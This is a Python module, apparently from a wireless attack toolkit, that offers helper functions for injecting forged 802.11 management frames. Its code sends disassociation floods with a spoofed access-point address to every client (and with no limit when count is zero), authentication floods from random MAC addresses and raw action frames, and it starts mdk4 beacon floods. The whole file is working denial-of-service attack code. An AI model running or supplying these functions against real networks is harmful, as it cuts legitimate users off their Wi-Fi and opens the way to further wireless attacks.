"""802.11 management frame injection helpers."""

from __future__ import annotations

import shutil
import subprocess
import time


class ManagementFrameInjector:
    def __init__(self, interface: str):
        self.interface = interface

    def disassoc_flood(self, bssid: str, target: str = "ff:ff:ff:ff:ff:ff", count: int = 50, interval: float = 0.05) -> int:
        from scapy.all import Dot11, Dot11Disas, RadioTap, sendp
        frame = RadioTap() / Dot11(type=0, subtype=10, addr1=target, addr2=bssid, addr3=bssid) / Dot11Disas(reason=8)
        sent = 0
        total = count if count > 0 else 10**12
        for _ in range(total):
            sendp(frame, iface=self.interface, verbose=False)
            sent += 1
            time.sleep(max(0.0, interval))
        return sent

    def action_frame(self, bssid: str, target: str = "ff:ff:ff:ff:ff:ff", category: int = 0, action: int = 0, count: int = 1) -> int:
        from scapy.all import Dot11, RadioTap, Raw, sendp
        frame = RadioTap() / Dot11(type=0, subtype=13, addr1=target, addr2=bssid, addr3=bssid) / Raw(bytes([category, action]))
        sendp(frame, iface=self.interface, verbose=False, count=max(1, count))
        return max(1, count)

    def auth_flood(self, bssid: str, count: int = 100, interval: float = 0.02) -> int:
        from scapy.all import Dot11, Dot11Auth, RadioTap, RandMAC, sendp
        sent = 0
        for _ in range(max(1, count)):
            src = str(RandMAC())
            frame = RadioTap() / Dot11(type=0, subtype=11, addr1=bssid, addr2=src, addr3=bssid) / Dot11Auth(algo=0, seqnum=1, status=0)
            sendp(frame, iface=self.interface, verbose=False)
            sent += 1
            time.sleep(max(0.0, interval))
        return sent

    def beacon_flood_mdk4(self, speed: int = 50) -> subprocess.Popen:
        if not shutil.which("mdk4"):
            raise RuntimeError("mdk4 not found.")
        return subprocess.Popen(["mdk4", self.interface, "b", "-s", str(speed)])
